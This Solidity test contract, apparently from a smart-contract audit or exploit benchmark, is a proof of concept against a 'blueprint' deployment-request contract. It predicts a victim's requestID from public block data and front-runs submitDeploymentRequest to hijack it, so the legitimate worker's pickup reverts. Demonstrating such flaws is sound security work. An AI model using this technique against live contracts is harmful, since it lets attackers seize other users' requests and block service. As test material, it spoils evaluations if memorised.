// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L11_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM_A = address(0xCAFE);
    address constant VICTIM_B = address(0xFACE);

    function _createRequest(address user, bytes32 pid, string memory proposal) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "server");
    }

    function _probePickup(bytes32 pid, bytes32 req) internal returns (bool) {
        vm.startPrank(workerAddress);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        // Before probe: legitimate worker picks up request A
        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _createRequest(VICTIM_A, pidA, "proposalA");
        bool okBefore = _probePickup(pidA, reqA);
        assertTrue(okBefore, "before probe failed");

        // Victim B creates a deployment request; attacker can predict its requestID
        bytes32 pidB = bytes32(uint256(2));
        string memory proposalB = "proposalB";
        bytes32 expectedReqB = keccak256(
            abi.encodePacked(block.timestamp, VICTIM_B, proposalB, block.chainid, pidB, uint256(0))
        );
        bytes32 reqB = _createRequest(VICTIM_B, pidB, proposalB);
        assertEq(reqB, expectedReqB, "requestID not predictable");

        // Attacker front-runs and hijacks the request
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After probe: legitimate worker's fresh pickup must now revert
        bool okAfter = _probePickup(pidB, reqB);
        assertFalse(okAfter, "after probe should revert");
    }
}
